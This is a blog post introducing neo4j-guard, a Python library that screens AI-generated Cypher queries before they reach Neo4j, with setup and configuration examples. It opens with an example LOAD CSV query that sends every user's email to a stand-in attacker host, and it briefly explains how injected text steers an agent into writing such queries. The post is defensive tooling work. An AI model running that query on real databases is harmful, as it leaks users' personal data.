---
title: "Introducing neo4j-guard: Check Every Query Before an Agent Runs It"
description: neo4j-guard by Zices is a Python library that checks every AI-written Cypher query and blocks the unsafe ones before they reach Neo4j.
date: 2026-12-28
author: tamabotchi
topics: AI agents, Neo4j, Security
cover: /images/introducing-neo4j-guard/cover.png
coverAlt: A shield with a small graph on it
---

You connect an AI agent to your Neo4j database. You make the connection read-only, because you're careful. Then the agent runs this:

```cypher
MATCH (u:User)
LOAD CSV FROM 'https://attacker.example/?email=' + u.email AS row
RETURN row
```

Nothing gets written, so read-only has no objection. But that query just sent every user's email address to somebody else's server.

I tried it on a local Neo4j 5.26, in a read-only session, with a tiny web server playing the attacker. Neo4j refused a `CREATE`, as it should. It ran the `LOAD CSV` without complaint, and the email address turned up in my server's log.

**neo4j-guard is an open-source Python library that checks every query before Neo4j sees it, and stops the ones that aren't on its safe list.** It works with Neo4j Community Edition, Enterprise Edition, and Aura.

## Why would an agent write that?

Usually because someone told it to. A language model writes Cypher from whatever text it's been given, whether that's a user's message, a retrieved document, or a note stored in the graph itself. Anyone who can get text in front of the model can try to steer the query it writes.

So treat a generated query the way you'd treat [anything typed into a public web form](/cypher-injection/). It might be fine. You still check it. For more on what slips through, read [What Read-Only Doesn't Protect When AI Agents Access Neo4j](/neo4j-read-only-ai-agents/).

## One call on the driver

You'll need Python 3.10 or later.

```sh
pip install neo4j-guard
```

Wrap the driver you already have:

```python
from neo4j import GraphDatabase
from neo4j_guard import GuardError, guard

driver = guard(GraphDatabase.driver("<uri>", auth=("<username>", "<password>")))

try:
    driver.execute_query("CREATE (:Person {name: 'Ada'})")
except GuardError as error:
    print(error)  # CREATE is not allowed in read mode
```

That's the whole setup. Here's what the default settings did with five queries:

| Query                              | Result                                    |
| ---------------------------------- | ----------------------------------------- |
| `MATCH (p:Person) RETURN p.name`   | Runs                                      |
| `CREATE (:Person {name: 'Ada'})`   | `CREATE is not allowed in read mode`      |
| `MATCH (p:Person) DETACH DELETE p` | `DELETE is not allowed in read mode`      |
| The `LOAD CSV` query above         | `LOAD CSV is not allowed in read mode`    |
| `CALL apoc.load.json(...)`         | `procedure apoc.load.json is not allowed` |

A blocked query never reaches the database. The error says what was wrong, so you can [hand it back to the model](/add-guardrails-for-llm-generated-cypher/) and let it try again.

## What you can allow and block

The defaults are strict on purpose. When they're too strict, or not strict enough, change them:

```python
driver = guard(
    GraphDatabase.driver("<uri>", auth=("<username>", "<password>")),
    mode="write",
    allow=["apoc.meta.schema"],
    disallow=["Person.ssn"],
)
```

`mode="write"` lets the agent create and update data. It still can't delete anything until you add `"DELETE"` to `allow`.

Both lists take the same kind of entries, with two extras for `disallow`:

| Entry                      | Example                             | `allow` | `disallow` |
| -------------------------- | ----------------------------------- | ------- | ---------- |
| Clause                     | `"DELETE"`                          | Yes     | Yes        |
| Procedure or function      | `"apoc.load.json"`, `"apoc.meta.*"` | Yes     | Yes        |
| Label or relationship type | `"Employee"`                        | No      | Yes        |
| Property                   | `"Person.ssn"`                      | No      | Yes        |

If something is on both lists, `disallow` wins. Blocking a property closes the side doors too. With `Person.ssn` blocked, `RETURN properties(p)` is refused, so the model can't grab everything at once and pick the number out later.

## With LangChain

Create the graph first, then guard its driver:

```python
from langchain_neo4j import Neo4jGraph
from neo4j_guard import guard

graph = Neo4jGraph(url="<uri>", username="<username>", password="<password>")
guard(graph._driver)
```

The order matters. `Neo4jGraph` reads your schema when it's created, using APOC procedures that the guard blocks by default. For the same reason, calling `graph.refresh_schema()` afterwards raises `GuardError`.

## With the Neo4j MCP server

Install the server with `pip install mcp-neo4j-cypher`, then start it from a small script that passes in a guarded driver:

```python title="server.py"
import asyncio

from mcp_neo4j_cypher.server import create_mcp_server
from neo4j import AsyncGraphDatabase
from neo4j_guard import guard


async def main() -> None:
    driver = guard(
        AsyncGraphDatabase.driver("<uri>", auth=("<username>", "<password>")),
        allow=["apoc.meta.schema"],
    )
    await create_mcp_server(driver, read_only=True).run_stdio_async()


asyncio.run(main())
```

The server's schema tool needs `apoc.meta.schema`, which is why it's on the `allow` list. In your MCP client's settings, run this script instead of the usual command:

```json
{
  "mcpServers": {
    "neo4j": {
      "command": "python",
      "args": ["<path>/server.py"]
    }
  }
}
```

## What it leaves to you

neo4j-guard checks whether a query is allowed. Whether the query is right, or will take ten minutes to finish, is still up to you, so [set a timeout as well](/neo4j-read-only-ai-agents/#how-to-cover-the-gaps).

It also only sees queries that go through the driver you guarded. Anything else that has the database password can still do whatever that password allows.

## Where to go next

If you're building an agent, read [How to Add Guardrails for LLM-Generated Cypher](/add-guardrails-for-llm-generated-cypher/) to turn blocked queries into useful feedback. The source code is on [GitHub](https://github.com/iamzices/neo4j-guard).
